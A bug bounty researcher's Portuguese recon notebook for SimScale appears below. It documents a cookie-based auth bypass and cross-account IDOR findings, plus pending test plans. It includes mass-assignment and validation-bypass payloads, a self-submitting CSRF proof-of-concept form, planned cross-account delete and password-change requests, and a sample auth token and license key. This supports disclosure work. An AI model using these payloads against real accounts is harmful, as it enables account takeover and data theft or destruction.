# SimScale — Recon & Findings Master Document

> **Plataforma:** Intigriti · **Programa:** SimScale (Public, Tier 2)
> **Contas:** 0xByteBound-accountA@intigriti.me · 0xByteBound-accountB@intigriti.me · dmaverick (accountC — independente)
> **Sessões:** 2026-03-13 (S1) · 2026-03-14 (S2)
> **Status:** 2 reports submetidos · 11 vetores pendentes

---

## Changelog

| Versão | Data | Descrição |
|---|---|---|
| v1.0 | 2026-03-13 | Recon passivo, accountA, sem proxy |
| v2.0 | 2026-03-13 | accountB + Burp ativo, HAR processado — 240 nós, 1 Critical, 15 High, 124 Medium |
| v3.0 | 2026-03-13 | SIM-2026-001 confirmado e submetido — Auth Bypass via Cookie Injection |
| v4.0 | 2026-03-14 | SIM-2026-002 confirmado e submetido — IDOR P1+P2+P3 |
| v5.0 | 2026-03-14 | Mapa completo atualizado — CSRF, Information Disclosure, vetores pendentes |

---

## 1. Stack & Infraestrutura

| Componente | Tecnologia | Observações |
|---|---|---|
| WAF / CDN | Cloudflare | Rate limiting ativo, bot protection |
| APM / Telemetria | New Relic | **OOS** — licenseKey exposta no JS (NRJS-a4c7482a04a796dc58e / accountID 2933070) |
| Frontend | Pouco JS | Superfície de sink XSS reduzida |
| SDK público | C# / .NET | `simscale-csharp-sdk` — OpenAPI generated, 1054+ models |
| API versioning | v0 + v1 + v2 + v3 | v0 e v3 não documentados no SDK — identificados via HAR |
| Auth | Cookie `authtoken` + Bearer token | Dois mecanismos coexistindo — cookie aceito em todos os endpoints confirmados |
| Cookie `uid` | Plaintext, sem proteção | **Root cause SIM-2026-001** — não validado contra sessão |
| Consent / Cookie | Osano | `osano_consentmanager` — não crítico |
| CMS | WordPress + plugin customizado | `simscale-logger v1.2.0` — paths `/wp/` ativos |
| CAD Engine | Microserviço `/csm/v2/` | Sessões, operações, topologia, visualização separados |
| Dataflow | `/dataflow-repository/` | Confirmado vulnerável — SIM-2026-002 P1 |

---

## 2. Assets em Escopo

| Asset | Tier | Tipo |
|---|---|---|
| `api.simscale.com` | Tier 2 | API URL |
| `https://www.simscale.com/*` | Tier 2 | Wildcard — Platform |
| `https://www.simscale.com/csm/*` | Tier 2 | CAD microservice |
| `https://www.simscale.com/dataflow-repository/*` | Tier 2 | Dataflow service |

**OOS:** `/forum/*`, third-party integrations, SDK C#, New Relic

---

## 3. Contas & IDs Mapeados

| Campo | accountA | accountB | accountC (dmaverick) |
|---|---|---|---|
| Email | `0xByteBound-accountA@intigriti.me` | `0xByteBound-accountB@intigriti.me` | `[REDACTED]` |
| Username | `0xByteBound_A` | `0xByteBoundB` | `[REDACTED]` |
| `uidExt` | `739370908` | `739370908` | `[REDACTED_UID]` |
| `projectId` | `6881073472616211502` | `1037605020807839417` | — |
| `spaceId` | `9d5cc967-6d76-4b04-84d6-fd19ea3775b1` | `8566b274-587b-4f2f-83d0-55f008228a57` | — |
| `specId` | `5801f4cb-afcd-4946-95a8-27f0d6a4fedf` | `8fd83747-8544-4317-819a-65e5e368884e` | — |
| `cadId` | — | `3c78a8d3-f04e-4dea-9369-af4d2ac7c1c5` | — |
| `cadStateId` | — | `4ae87978-49e5-4dbc-82fb-67ebccc1a106` | — |
| `sessionId` | — | `91a4e979-846f-453c-b2b1-020c38a184f5` | — |
| `materialGroupId` | `internal:af500b1b-bafb-421d-afa3-c976dc706f52` | — | — |

> ⚠️ accountA e accountB compartilham o mesmo `uidExt` (739370908) — servidor agrupa contas `@intigriti.me` pelo domínio. Cross-account tests requerem accountC (dmaverick).

---

## 4. Arquitetura de Autenticação

```
Cookie: authtoken = base64(uid:session_token)
Cookie: uid       = plaintext uid  ← NÃO validado contra sessão (root cause SIM-2026-001)

Formato authtoken:
  base64("739370908:AzFLX_b4gePD5SsDBsxrNVHzTSWBEMRZ_4R2YVHpg_0")

Decode:
  uid_part     = 739370908
  session_token = 32 bytes alta entropia (não derivado do uid)

Fluxo vulnerável:
  Authentication → session_token dentro do authtoken → válido? SIM/NÃO
  Authorization  → uid cookie (plaintext)            → qual usuário? ← NÃO VALIDADO
```

---

## 5. Findings — Status Completo

### ✅ Submetidos

#### SIM-2026-001 — Auth Bypass via Insecure Cookie Architecture
```
Severity  : CRITICAL — CVSS 9.1 (AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N)
Type      : CWE-285 Improper Authorization / Broken Authentication
Asset     : SimScale Platform (Tier 2)
Status    : Em triagem — triager solicitou esclarecimento (respondido)

Root cause: uid cookie usado para autorização sem cross-validation
            contra o session_token autenticado

Endpoints confirmados:
  GET /api/v1/users/user                → 200 — PII + Intercom JWT
  GET /api/v2/users/{uid}/balances      → 200 — quotas financeiras expostas

Dados expostos:
  uidExt, username, emailAddress, firstname, lastname,
  organizationStatus, isEnabled, isActivated, intercomUserJwt (válido 24h),
  cpuSeconds, gpuSeconds, quantitativeSimulations, billing period

Endpoints write não testados (potencial ATO completo):
  PUT  /api/v1/users/{username}               ← modificar perfil
  PUT  /api/v2/users/{uid}/password           ← trocar senha
  POST /api/v2/users/{uid}/email              ← trocar email
  DELETE /api/v1/users/{uid}/sessions         ← invalidar sessões
  GET  /api/v1/users/{uid}/api-keys           ← API keys
```

#### SIM-2026-002 — IDOR Cross-Account (P1 + P2 + P3)
```
Severity  : HIGH — CVSS 8.1 (AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:L/A:N)
Type      : CWE-639 Insecure Direct Object Reference
Asset     : SimScale Platform (Tier 2)
Status    : Submetido — aguardando triagem

Root cause: server autentica sessão mas não valida ownership
            do resource identifier solicitado

P1 — Project Token IDOR:
  GET /api/v3/projects/{projectId}/token                    → 200 ✅
  GET /dataflow-repository/projects/{projectId}/dataflows   → 200 ✅
  GET /api/v3/projects/{projectId}/edit/request             → 403 (investigar)
  GET /api/v3/projects/{projectId}/viewers?t={ts}           → 403 (investigar)

P2 — CAD Files IDOR:
  GET /csm/v2/projects/{projectId}/cads                              → 200 ✅
  GET /csm/v2/cads/{cadId}/states/{stateId}/thumbnail                → 200 ✅
  GET /csm/v2/cads/{cadId}/states/{stateId}/bounding-box             → 200 ✅
  GET /csm/v2/cads/{cadId}/states/{stateId}/faults                   → 200 ✅

P3 — Simulation Spec IDOR:
  GET /api/v1/spec/simulation/{specId}                      → 200 ✅
```

---

### 🔴 Pendentes — Alta Prioridade

#### P4 — Mass Assignment: publicPermission
```
Endpoints:
  POST /api/v1/projects/{username}
  PUT  /api/v3/projects/{projectId}

Hipótese: campos write, manage, billableAction dentro de publicPermission
          são controlados pelo cliente — eleva permissões ou executa
          ações pagas sem crédito

Payloads a testar:
  {"publicPermission": {"write": true, "manage": true, "billableAction": true}}
  {"memberPermissions": [{"uid": "[REDACTED_UID]", "role": "OWNER"}]}
  {"publicPermission": {"billableAction": true}}
```

#### P5 — validate=false: Input Bypass na Simulation Engine
```
Endpoint:
  PUT /api/v1/spec/simulation/{specId}?validate=false

Hipótese: parâmetro deliberadamente bypassa validações server-side
          — injeta valores extremos na engine de simulação

Payloads:
  {"numProcessors": -1}
  {"maxRunTime": 999999999}
  {"absoluteTolerance": null}
  {"absoluteTolerance": "NaN"}
  {"absoluteTolerance": 1e999}
  {"numCellsCoarsestLevel": 0}

Pré-requisito: simulação ativa configurada em accountB
```

#### P8 — IDOR Write Ops (Cross-Account Modify/Delete)
```
Contexto: SIM-2026-002 confirmou read cross-account.
          Write ops intencionalmente não testadas — testar agora.

Endpoints:
  PUT    /api/v3/projects/{projectId}               ← modificar projeto alheio
  PUT    /api/v1/spec/simulation/{specId}            ← modificar simulação alheia
  POST   /csm/v2/projects/{projectId}/import-cad-from-s3  ← injetar CAD
  DELETE /csm/v2/cads/{cadId}                       ← deletar CAD alheio
  DELETE /api/v3/projects/{projectId}               ← deletar projeto alheio

Impacto se confirmado: HIGH → CRITICAL (destruição/modificação de dados proprietários)
```

#### CSRF-1/2/3 — CSRF via Cookie Fallback
```
Contexto: endpoints POST/PUT/DELETE sem CSRF token identificados.
          SIM-2026-001 confirmou que authtoken cookie é aceito
          sem Authorization: Bearer → CSRF provavelmente explorável.

Passo 1 — Confirmar cookie aceito sem Bearer:
  POST /api/v1/projects/0xByteBoundB
  Cookie: authtoken=<token>
  # Authorization header: AUSENTE
  → Se 200/201: CSRF é real

Passo 2 — Verificar SameSite do cookie:
  Set-Cookie: authtoken=...; SameSite=?
  SameSite=None/ausente → CRITICAL
  SameSite=Lax          → MEDIUM
  SameSite=Strict       → mitigado

Endpoints críticos:
  POST /api/v1/projects/{username}           ← criar projeto / tornar público
  PUT  /api/v3/projects/{projectId}          ← modificar projeto
  PUT  /api/v1/spec/simulation/{specId}      ← alterar simulação
  POST /api/v2/users/{uid}/invites           ← forçar convite para attacker

PoC HTML (se confirmado):
  <form action="https://www.simscale.com/api/v1/projects/VICTIM" method="POST">
    <input name='{"name":"csrf-pwned","publicPermission":{"write":true},"x"' value='"}'>
  </form>
  <script>document.forms[0].submit()</script>

Encadeamento:
  CSRF + SIM-2026-001 → forçar vítima a executar ação + ler dados resultantes
  CSRF + SIM-2026-002 → forçar criação de recurso + IDOR para acessar
```

---

### 🟠 Pendentes — Média Prioridade

#### ID-1 — Information Disclosure: Viewers uidExt Leak
```
Endpoint:
  GET /api/v3/projects/{projectId}/viewers?t={timestamp}

Status atual: 403 com projeto privado
Hipótese: funciona com projeto público ou compartilhado

Teste:
  1. Criar projeto público em accountA
  2. Acessar com dmaverick (accountC)
  3. Consultar viewers com accountB
  → Deve retornar uidExt de dmaverick em tempo real

Impacto encadeado (crítico):
  viewers leak uid → uid + SIM-2026-001 cookie injection → ATO sem conhecer uid previamente
  viewers leak uid → uid + SIM-2026-002 IDOR → acesso a dados da vítima
```

#### ID-2 — Information Disclosure: Jobs History Cross-Account
```
Endpoints:
  GET /api/v1/jobs?from={ts}&to={ts}
  GET /api/v1/jobs?from={ts}&to={ts}&userId={uid}

Hipótese: manipulando userId e intervalos de data é possível enumerar
          histórico de processamento de outros usuários

Expõe: quando simularam, créditos consumidos, projectIds ativos, duração dos jobs
```

#### ID-3 — Activation Token em URL (Token Leak via GET)
```
Endpoint:
  GET /AccountActivation?email=victim@example.com&token=86ee003b-ca6c-4945-812e-45a734ed7029

Problemas:
  → Token exposto em server logs (access.log, nginx, Cloudflare)
  → Token vaza via Referer header para recursos externos
  → Token vaza em analytics (New Relic RUM, GTM)

Vetores a testar:
  1. Token ainda válido após ativação? (reutilização)
  2. Token de userA ativa conta de userB? (account takeover)
  3. Token expira? Em quanto tempo?
  4. Referer leak: abrir link externo da página de ativação
```

#### P6 — Auth Bypass em Endpoint Legado v0
```
Endpoint:
  GET /api/v0/materialgroups/internal:af500b1b-bafb-421d-afa3-c976dc706f52

Prefixo internal: sugere recurso restrito a admins/sistema
Testar: retorna dados de outros usuários? Aceita IDs arbitrários?
        Cross-account com ID de materialgroup de accountB?
```

#### P7 — Activation Token Reuse / Account Takeover
```
Ver ID-3 acima — extensão do teste com foco em ATO:
  → Token de userA usado para ativar/reativar conta de userB
  → Token válido indefinidamente após uso
  → Pré-requisito: registrar nova conta para capturar token fresco
```

---

### 🟡 Pendentes — Baixa Prioridade / Info

#### P9 — CSRF sem Cookie Fallback (se Bearer obrigatório)
```
Se Bearer for obrigatório em todos os endpoints → CSRF mitigado
Documentar como informacional se confirmado
Endpoints: POST /api/v2/users, POST /wp-json/simscale-logger/v1/logs
```

#### P10 — Enumeração de intention= não documentados
```
GET /api/v1/projects?intention=adminOverride
GET /api/v1/projects?intention=debug
GET /api/v1/projects?intention=internalOverride
GET /api/v1/projects?intention=bypass
GET /api/v1/projects?intention=deleteItem
→ Comportamento muda? Dados extras? Filtros bypassados?
```

#### P11 — IDs Sequenciais em /v0/cad-samples/
```
GET /v0/cad-samples/1 → /v0/cad-samples/13+
→ Enumerar além do range documentado
→ Retorna amostras privadas de usuários?
```

---

## 6. Resumo de Prioridades — Próxima Sessão

```
ORDEM RECOMENDADA:

1. CSRF-1    Confirmar cookie aceito sem Bearer + SameSite flag    ← 10 min, alto impacto
2. P8        IDOR write ops (modify/delete cross-account)          ← usar IDs já mapeados
3. ID-1      Viewers leak com projeto público                      ← criar projeto público
4. P4        Mass assignment publicPermission                      ← payload pronto
5. P5        validate=false engine bypass                          ← requer simulação ativa
6. ID-2      Jobs history cross-account                            ← rápido de testar
7. ID-3/P7   Activation token — nova conta necessária              ← capturar token fresco
8. P6        /api/v0/ legacy internal: endpoint                    ← ID já mapeado
9. P10       intention= enumeration                                ← último, baixo risco
```

---

## 7. Pré-requisitos para Próxima Sessão

```
□ Relogar accountA, accountB, dmaverick — authtokens expiram
□ Burp ativo desde o login — capturar novos IDs e SameSite flags
□ Projeto público criado em accountA (para ID-1 viewers test)
□ Simulação ativa configurada em accountB (para P5)
□ Nova conta registrada mas NÃO ativada (para ID-3/P7 activation token)
□ HAR fresh de accountA — extrair cadId de accountA para P8
```

---

## 8. Endpoints Mapeados — Referência Completa

```
# Auth
POST /api/v1/auth/validate
POST /api/v2/users                           ← registro

# Users
GET  /api/v1/users/user                      ✅ IDOR confirmado (SIM-2026-001)
GET  /api/v1/users/{username}
PUT  /api/v1/users/{username}                ← write — não testado
GET  /api/v2/users/{uid}/balances            ✅ IDOR confirmado (SIM-2026-001)
GET  /api/v2/users/{uid}/invites
GET  /api/v1/users/{uid}/api-keys
PUT  /api/v2/users/{uid}/password            ← write — não testado
POST /api/v2/users/{uid}/email               ← write — não testado
DELETE /api/v1/users/{uid}/sessions          ← write — não testado

# Projects
GET  /api/v1/projects?intention=
POST /api/v1/projects/{username}             ← CSRF alvo + mass assignment
GET  /api/v3/projects/{projectId}
PUT  /api/v3/projects/{projectId}            ← CSRF alvo + IDOR write
GET  /api/v3/projects/{projectId}/token      ✅ IDOR confirmado (SIM-2026-002 P1)
GET  /api/v3/projects/{projectId}/viewers?t= ← 403 — investigar com projeto público
GET  /api/v3/projects/{projectId}/edit/request ← 403 — investigar

# Simulations
GET  /api/v1/spec/simulation/{specId}        ✅ IDOR confirmado (SIM-2026-002 P3)
PUT  /api/v1/spec/simulation/{specId}        ← write — não testado
PUT  /api/v1/spec/simulation/{specId}?validate=false ← engine bypass

# CAD Microservice
GET  /csm/v2/projects/{projectId}/cads                          ✅ IDOR confirmado
GET  /csm/v2/cads/{cadId}/states/{stateId}/thumbnail            ✅ IDOR confirmado
GET  /csm/v2/cads/{cadId}/states/{stateId}/bounding-box         ✅ IDOR confirmado
GET  /csm/v2/cads/{cadId}/states/{stateId}/faults               ✅ IDOR confirmado
DELETE /csm/v2/cads/{cadId}                                     ← write — não testado
POST /csm/v2/projects/{projectId}/import-cad-from-s3            ← write — não testado

# Dataflow
GET  /dataflow-repository/projects/{projectId}/dataflows        ✅ IDOR confirmado (SIM-2026-002 P1)

# Jobs
GET  /api/v1/jobs?from=&to=&userId=          ← enumeration — não testado

# Legacy
GET  /api/v0/materialgroups/internal:{id}    ← não testado — internal: prefix
GET  /v0/cad-samples/{id}                    ← IDs sequenciais 1–13+

# Account
GET  /AccountActivation?email=&token=        ← token em URL — não testado
GET  /api/v1/engineering-ai/projects/{id}/ai-access

# WordPress
POST /wp-json/simscale-logger/v1/logs
GET  /wp-json/simscale-logger/v1/logs
```

---

*Última atualização: 2026-03-14 — Sessão 2 concluída*
